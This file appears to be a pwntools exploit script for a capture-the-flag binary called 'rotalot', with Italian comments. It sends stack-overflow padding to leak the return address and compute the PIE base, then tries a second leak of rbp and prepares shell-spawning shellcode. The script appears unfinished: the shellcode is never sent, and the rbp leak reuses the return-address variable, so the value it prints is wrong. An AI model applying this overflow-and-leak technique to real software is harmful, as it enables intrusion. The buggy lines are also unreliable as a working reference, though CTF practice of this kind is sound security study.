#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# This exploit template was generated via:
# $ pwn template rotalot
from pwn import *

# Set up pwntools for the correct architecture
exe = context.binary = ELF(args.EXE or 'rotalot')

# Many built-in settings can be controlled on the command-line and show up
# in "args".  For example, to dump all data sent/received, and disable ASLR
# for all created processes...
# ./exploit.py DEBUG NOASLR



def start(argv=[], *a, **kw):
    '''Start the exploit against the target.'''
    if args.GDB:
        return gdb.debug([exe.path] + argv, gdbscript=gdbscript, *a, **kw)
    else:
        return process([exe.path] + argv, *a, **kw)

# Specify your GDB script here for debugging
# GDB will be launched if the exploit is run via e.g.
# ./exploit.py GDB
gdbscript = '''
tbreak main
continue
'''.format(**locals())

#===========================================================
#                    EXPLOIT GOES HERE
#===========================================================
# Arch:     amd64-64-little
# RELRO:      Full RELRO
# Stack:      No canary found
# NX:         NX unknown - GNU_STACK missing
# PIE:        PIE enabled
# Stack:      Executable
# RWX:        Has RWX segments
# Stripped:   No



# Posso pre-ruotare i byte
def pre_rot(data: bytes) -> bytes:
    return bytes((b-1337) %256 for b in data)


# Così mi leakko l'indirizzo di ritorno
main_addr_leak = b"A"*144 + b"A"*4 + b"A"*8

rbp_addr_leak = b"A"*144 + b"A"*4
ret_offset = 0x000000000001594


payload_prerot_main_addr_leak = pre_rot(main_addr_leak)
paylaod_preto_rbp_add_leak = pre_rot(rbp_addr_leak)

shellcode = asm(shellcraft.sh())

io = start()

io.sendlineafter(b"> N (1-25): ",b"1337")

io.sendafter(b"> Input: ", payload_prerot_main_addr_leak)

io.recvuntil(main_addr_leak)




ret_addr = io.recv(6)
ret_int = u64(ret_addr.ljust(8,b"\x00"))

print(f"Il return si trova a {hex(ret_int)}")
base = ret_int - ret_offset

print(f"La base dell'ELF si trova a {hex(base)}")

io.recvuntil(b" (y/n) ")

io.sendline(b"y")

io.sendafter(b"> Input: ", paylaod_preto_rbp_add_leak)

io.recvuntil(rbp_addr_leak)

rbp_addr = io.recv(6)
rbp_addr_int = u64(ret_addr.ljust(8,b"\x00"))

print(f"Il rbp si trova a {hex(ret_int)}")

io.interactive()

